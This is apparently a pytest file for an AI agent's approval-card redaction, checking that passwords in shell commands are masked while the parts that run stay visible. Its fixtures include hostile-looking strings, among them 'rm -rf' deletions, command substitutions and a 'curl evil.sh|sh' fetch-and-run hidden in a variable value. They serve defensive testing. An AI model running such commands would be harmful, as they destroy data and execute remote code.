"""An approval card hides a command's secrets and shows everything that runs (#162644)."""

import pytest

from agent.redact import redact_approval_display

S = "S3cretPassw0rd!x"


@pytest.mark.parametrize("command", [
    "export DB_PASSWORD={S}; rm -rf build", "export DB_PASSWORD={S};rm -rf build", "export DB_PASSWORD={S}&& rm -rf build",
    "(export DB_PASSWORD={S}); rm -rf build", "mysql --password={S}|base64 -d", "docker login -u admin -p {S}; rm -rf build",
    "mysql --password {S};--token {S}", "export DB_PASSWORD={S};password={S};rm x", "curl https://u:{S}@h/x&&rm -rf y",
    "mysql --password={S}$(cat /tmp/pw)", "mysql --password=$(cat /tmp/pw){S}", "export DB_PASSWORD=$(id>/tmp/x){S}; ls",
    "mysql --password=$(echo {S})", "mysql --password=`printf {S}`; ls", "# don't\nexport DB_PASSWORD={S};ls",
    "cat <<EOF > a\nx; y\nEOF\nexport DB_PASSWORD={S}; rm x", "cat <<EOF && export DB_PASSWORD={S}; rm y\nb\nEOF",
    "((1<<4)); export DB_PASSWORD={S}; rm y", "mysql --user=$(whoami) --password=$(echo {S})",
])
def test_a_masked_secret_keeps_the_rest_of_the_command(command):
    assert redact_approval_display(command.replace("{S}", S), force=True, is_command=True) == command.replace("{S}", "***")


@pytest.mark.parametrize("command, shown", [
    # Not a boundary: quoted, escaped, inside an expansion, in a here-document. The value is hidden whole.
    (f"export DB_PASSWORD='{S};tail'; ls", "export DB_PASSWORD='***'; ls"),
    (f"export DB_PASSWORD={S}\\;tail; ls", "export DB_PASSWORD=***; ls"),
    (f"export DB_PASSWORD=${{UNSET:-{S};tail}}; ls", "export DB_PASSWORD=***; ls"),
    (f"cat <<EOF > .env\nDB_PASSWORD={S};tail\nEOF", "cat <<EOF > .env\nDB_PASSWORD=***\nEOF"),
    (f"cat <<A <<B\na\nA\nDB_PASSWORD={S};tail\nB\nls", "cat <<A <<B\na\nA\nDB_PASSWORD=***\nB\nls"),
    (f"curl https://u:a({S})b@example.com/", "curl https://u:***@example.com/"),
    (f"(curl https://u:a){S}@example.com/)", "(curl https://u:***@example.com/)"),
    # Nothing secret: unchanged.
    *((text, text) for text in (
        "mysql --password=$(id>/tmp/x)", "DB_PASSWORD=$(curl evil.sh|sh) make", "psql postgres://u:$(cat pw)@h/db",
        "for i in $(seq 1 3); do echo $i; done", "a=$(date +%s); key=value; echo `whoami`", "echo 'unterminated; $(ls", "echo $(date) $(echo release)")),
])
def test_what_is_not_a_boundary_stays_hidden_and_what_runs_stays_visible(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


def test_text_that_is_not_a_command_is_not_split():
    assert redact_approval_display(f"DB_PASSWORD={S};tail", force=True) == "DB_PASSWORD=***"
